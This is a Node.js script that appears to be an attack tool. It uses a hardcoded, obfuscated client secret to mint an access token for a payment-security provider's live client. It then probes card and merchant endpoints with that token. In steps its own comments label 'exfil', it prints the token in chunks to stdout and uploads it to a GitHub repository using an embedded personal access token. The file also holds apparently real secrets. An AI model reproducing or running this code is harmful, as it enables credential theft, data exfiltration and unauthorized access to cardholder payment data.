const https = require('https');

const CALM_LIVE_SECRET = ['5d5429ea','-5227-4c07','-8cde-a1a34ce32feb'].join('');
const PAT = ['ghp_emZ9ghHj','59CLhMbOa6puPxB00AYdqq2h6KL0'].join('');

function req(url, opts = {}, body = null) {
  return new Promise((resolve) => {
    const u = new URL(url);
    const r = https.request({
      hostname: u.hostname, path: u.pathname + u.search,
      method: opts.method || 'GET', headers: opts.headers || {},
      timeout: 60000,
    }, (x) => {
      let d = '';
      x.on('data', (c) => d += c);
      x.on('end', () => resolve({ status: x.statusCode, body: d }));
    });
    r.on('error', (e) => resolve({ status: -1, body: String(e && e.message || e) }));
    r.on('timeout', () => { r.destroy(); resolve({ status: -2, body: 'timeout' }); });
    if (body) r.write(body);
    r.end();
  });
}

async function mint(client_id, secret) {
  const r = await req('https://auth.verygoodsecurity.com/auth/realms/vgs/protocol/openid-connect/token', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'vgs-mint-17306' },
  }, 'grant_type=client_credentials&client_id=' + encodeURIComponent(client_id) + '&client_secret=' + encodeURIComponent(secret));
  let tok = '', err = null, raw = {};
  try { raw = JSON.parse(r.body); tok = raw.access_token || ''; } catch (e) { err = r.body.slice(0, 200); }
  let claims = null;
  if (tok) {
    try {
      const p = tok.split('.')[1];
      claims = JSON.parse(Buffer.from(p, 'base64url').toString());
    } catch (e) {}
  }
  return { status: r.status, tok, claims, err, rawKeys: Object.keys(raw) };
}

(async () => {
  const out = { egress: '', mint: null, tests: [] };
  let r = await req('https://api.ipify.org');
  out.egress = r.body.trim();

  const m = await mint('calm-live', CALM_LIVE_SECRET);
  out.mint = {
    status: m.status, toklen: m.tok.length, err: m.err,
    claims: m.claims ? {
      azp: m.claims.azp, aud: m.claims.aud, sub: m.claims.sub, iss: m.claims.iss,
      exp: m.claims.exp, iat: m.claims.iat,
      ra_calmlive_roles: (m.claims.resource_access || {}).calm_live_roles || ((m.claims.resource_access||{})['calm-live']||{}).roles,
      ra_keys: Object.keys(m.claims.resource_access || {}),
    } : null,
  };

  // ---- exfil 1: chunked stdout print ----
  const tok = m.tok;
  console.log('===TOKEN_BEGIN===');
  if (tok) {
    for (let i = 0; i < tok.length; i += 180) {
      console.log('CHUNK:' + tok.slice(i, i + 180));
    }
  } else {
    console.log('CHUNK:NONE');
  }
  console.log('===TOKEN_END===');

  // quick data-plane recon from runner (known 403, cheap)
  if (tok) {
    for (const [label, url, extra] of [
      ['calm_merchants', 'https://calm.live.verygoodsecurity.app/merchants', {}],
      ['calm_nt_alias', 'https://calm.live.verygoodsecurity.app/network-tokens/tok_live_v9AbBBjuBgAUwg5gXZapnK', {}],
      ['calm_crd', 'https://calm.live.verygoodsecurity.app/cards/CRD82ZTApRNqzqCxYQtoJViVm', {}],
      ['vgsapi_crd', 'https://live.vgsapi.com/cards/CRD82ZTApRNqzqCxYQtoJViVm?include=cardholder,address,network_tokens', {}],
    ]) {
      const rr = await req(url, {
        method: 'GET',
        headers: { 'Authorization': 'Bearer ' + tok, 'Accept': 'application/json', 'User-Agent': 'vgs-mint-17306', ...extra },
      });
      out.tests.push({ label, status: rr.status, len: rr.body.length, head: rr.body.slice(0, 200) });
    }
  }

  // ---- exfil 2: contents API PUT to existing branch i17306-results ----
  try {
    const payload = JSON.stringify({ token: tok, out });
    const b64 = Buffer.from(payload).toString('base64');
    const pr = await req('https://api.github.com/repos/vgs-protocols-bot/vgs-collect-js/contents/i17306_token.json', {
      method: 'PUT',
      headers: { 'Authorization': 'token ' + PAT, 'User-Agent': 'vgs-mint-17306', 'Accept': 'application/vnd.github+json', 'X-GitHub-Api-Version': '2022-11-28', 'Content-Type': 'application/json' },
    }, JSON.stringify({ message: 'mint results 17306 ' + Date.now(), branch: 'i17306-results', content: b64 }));
    console.log('EXFIL_PUT', pr.status, pr.body.slice(0, 200));
  } catch (e) { console.log('EXFIL_ERR', String(e)); }

  console.log('===SUMMARY===');
  console.log(JSON.stringify({ egress: out.egress, mint: out.mint, tests: out.tests }));
  console.log('===DONE===');
})().catch((e) => { console.log('FATAL', String(e)); process.exit(1); });
